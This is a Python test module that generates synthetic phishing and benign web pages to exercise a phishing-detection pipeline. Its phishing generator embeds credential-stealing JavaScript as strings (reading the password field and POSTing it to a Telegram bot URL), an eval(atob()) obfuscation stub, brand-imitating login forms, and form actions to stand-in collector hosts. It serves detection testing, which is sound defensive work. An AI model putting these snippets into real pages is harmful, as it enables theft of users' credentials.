"""Synthetic pages for tests and the offline smoke run (``main.py demo``).

These are NOT a training set: they only exercise the pipeline end to end
without network access or API keys. Classes overlap on purpose (benign
login pages, phishing pages without a brand) so the model is not trivial.
Real metrics only come from real PhishTank/Tranco data.
"""
from __future__ import annotations

import random

BRANDS = [("Microsoft", "microsoft.com"), ("PayPal", "paypal.com"), ("Google", "google.com"),
          ("Amazon", "amazon.com"), ("Apple", "apple.com"), ("Netflix", "netflix.com"), ("", "")]
BENIGN_SITES = ["news-daily", "greenbike", "cookingclub", "univ-campus", "cityhall", "techblog", "travelbook",
                "shopwise", "petcare", "musicstore", "openlibrary", "fitnesspro", "localbank", "hostingco"]
TLDS_BENIGN = ["com", "org", "es", "net", "edu", "co.uk", "de"]
TLDS_PHISH = ["xyz", "top", "com", "online", "site", "info", "click", "net"]


def _headers(rng, php: bool, secure: bool):
    h = [("Content-Type", "text/html; charset=UTF-8"),
         ("Server", rng.choice(["nginx", "Apache/2.4.41 (Ubuntu)", "cloudflare", "LiteSpeed"]))]
    if php:
        h.append(("X-Powered-By", "PHP/7.4.33"))
    if secure:
        h += [("Strict-Transport-Security", "max-age=31536000"), ("X-Frame-Options", "SAMEORIGIN"),
              ("Content-Security-Policy", "default-src 'self'"), ("Set-Cookie", "sid=<redacted>; Secure; HttpOnly")]
    return h


def phishing_page(rng: random.Random, i: int) -> dict:
    brand, legit = rng.choice(BRANDS)
    host = f"{rng.choice(['secure', 'login', 'verify', 'account', 'update'])}-{brand.lower() or 'portal'}{i}.{rng.choice(TLDS_PHISH)}"
    if rng.random() < 0.2:
        host = f"{rng.choice(BENIGN_SITES)}{i}.{rng.choice(TLDS_BENIGN)}"  # compromised site
    path = rng.choice(["/owa/index.php", "/signin/", "/verify/account.html", "/wp-content/x/login.php", "/"])
    url = f"{'https' if rng.random() < 0.6 else 'http'}://{host}{path}"
    exfil = rng.random()
    if exfil < 0.35:
        action = f"https://collect{i}.{rng.choice(TLDS_PHISH)}/post.php"
    elif exfil < 0.55:
        action = "next.php"
    elif exfil < 0.7:
        action = ""
    else:
        action = "#"
    js = ""
    if rng.random() < 0.5:
        js += 'var u="https://api.telegram.org/bot%d/sendMessage";' % i
    if rng.random() < 0.5:
        js += 'eval(atob("dmFyIGE9MTs="));'
    if rng.random() < 0.6:
        js += 'var p=document.querySelector("input[type=password]").value;fetch(u,{method:"POST",body:p});'
    if rng.random() < 0.3:
        js += 'document.addEventListener("contextmenu",function(e){e.preventDefault()});'
    title = f"Sign in to your {brand} account" if brand and rng.random() < 0.8 else rng.choice(["Login", "Verify", "Account"])
    pwd = '<input type="password" name="passwd" placeholder="Password">' if rng.random() < 0.9 else '<input type="text" name="pass">'
    logo = f'<img src="https://{legit}/logo.png" alt="{brand}">' if brand and rng.random() < 0.6 else ""
    links = "".join('<a href="#">Help</a>' for _ in range(rng.randint(0, 4)))
    html = f"""<!doctype html><html><head><title>{title}</title></head><body>{logo}
<h2>{brand} {rng.choice(['Sign in', 'Verify your identity', 'Unusual activity detected', 'Login'])}</h2>
<form method="post" action="{action}"><label>Email or phone</label><input type="email" name="login">
{pwd}<input type="hidden" name="ip" value="1"><button type="submit">Sign in</button></form>{links}
<script>{js}</script><p>{rng.choice(['Your account will be suspended.', 'Please confirm your password.', ''])}</p>
<div>{_filler(rng, 0, 220)}</div>{_cdn(rng)}{_footer(rng, brand)}</body></html>"""
    return {"url": url, "label": 1, "source": "synthetic", "collected_at": "2026-01-01T00:00:00+00:00",
            "page_type": "phish", "fetch": _fetch(url, html, _headers(rng, php=rng.random() < 0.6, secure=rng.random() < 0.15))}


def benign_page(rng: random.Random, i: int) -> dict:
    site = f"{rng.choice(BENIGN_SITES)}{i}"
    tld = rng.choice(TLDS_BENIGN)
    host = f"{rng.choice(['www.', '', 'accounts.', 'shop.'])}{site}.{tld}"
    kind = rng.random()
    path = "/" if kind < 0.4 else rng.choice(["/login", "/account/signin", "/blog/post-12", "/products?id=3", "/contact"])
    url = f"https://{host}{path}"
    links = "".join(f'<a href="/{p}">{p}</a>' for p in rng.sample(
        ["about", "news", "blog", "help", "privacy", "terms", "careers", "contact", "shop", "faq", "team"], rng.randint(3, 11)))
    ext_links = "".join(f'<a href="https://{d}/">{d}</a>' for d in rng.sample(["twitter.com", "facebook.com", "github.com", "youtube.com"], rng.randint(0, 3)))
    form = ""
    if "login" in path or "signin" in path or rng.random() < 0.15:
        action = rng.choice(["/session", "/login", f"https://auth.{site}.{tld}/login", "https://accounts.google.com/o/oauth2/auth"])
        form = f"""<form method="post" action="{action}"><label>Username</label><input type="text" name="username">
<label>Password</label><input type="password" name="password"><input type="hidden" name="csrf" value="x">
<button>Log in</button></form>"""
    elif rng.random() < 0.5:
        form = '<form action="/search" method="get"><input type="text" name="q"><button>Search</button></form>'
    mention = rng.choice(["", "Sign in with Google", "Follow us on Facebook", "Download on the App Store", "Pay with PayPal"])
    js = rng.choice(["", 'window.dataLayer=window.dataLayer||[];function gtag(){dataLayer.push(arguments)}',
                     'fetch("/api/items").then(r=>r.json()).then(d=>render(d));',
                     'document.getElementById("q").value="";'])
    scripts = rng.choice(["", '<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>',
                          '<script src="https://www.googletagmanager.com/gtag/js?id=G-1"></script>', '<script src="/static/app.js"></script>'])
    html = f"""<!doctype html><html><head><title>{site.title()} - {rng.choice(['Home', 'Welcome', 'Sign in', 'Blog'])}</title>
<link rel="stylesheet" href="/static/site.css"><link rel="icon" href="/favicon.ico">{scripts}</head><body>
<nav>{links}</nav><h1>{site}</h1><p>{' '.join(rng.choice(['lorem', 'ipsum', 'news', 'product', 'community', 'service']) for _ in range(rng.randint(3, 200)))}</p>
{form}<p>{mention}</p><footer>{'&copy; 2026 ' if rng.random() < 0.7 else ''}{site} {ext_links}</footer><script>{js}</script></body></html>"""
    return {"url": url, "label": 0, "source": "synthetic", "collected_at": "2026-01-01T00:00:00+00:00",
            "page_type": "login" if form and "password" in form else "page",
            "fetch": _fetch(url, html, _headers(rng, php=rng.random() < 0.15, secure=rng.random() < 0.6))}


def _filler(rng, lo, hi):
    words = ["lorem", "ipsum", "terms", "privacy", "help", "service", "account", "news", "cookie", "policy"]
    return " ".join(rng.choice(words) for _ in range(rng.randint(lo, hi)))


def _footer(rng, brand):
    if rng.random() < 0.5:
        return ""
    nav = "".join(f'<a href="{rng.choice(["#", "/help", "https://www.example.org/privacy"])}">{w}</a>'
                  for w in rng.sample(["Privacy", "Terms", "Help", "Cookies", "Contact", "About"], rng.randint(2, 6)))
    return f"<footer>&copy; 2026 {brand or 'Portal'} {nav}</footer>"


def _cdn(rng):
    return rng.choice(["", '<script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>',
                       '<link rel="stylesheet" href="https://maxcdn.bootstrapcdn.com/bootstrap/4.0.0/css/bootstrap.min.css">'])


def _fetch(url, html, headers):
    return {"requested_url": url, "final_url": url, "status": 200, "ok": True, "html": html,
            "content_type": "text/html", "request_headers": {"User-Agent": "test"},
            "response_headers": headers, "redirect_chain": [], "error": "", "fetched_at": "2026-01-01T00:00:00+00:00"}


def make_observations(n_per_class: int = 150, seed: int = 0) -> list[dict]:
    rng = random.Random(seed)
    obs = [phishing_page(rng, i) for i in range(n_per_class)] + [benign_page(rng, i) for i in range(n_per_class)]
    rng.shuffle(obs)
    return obs
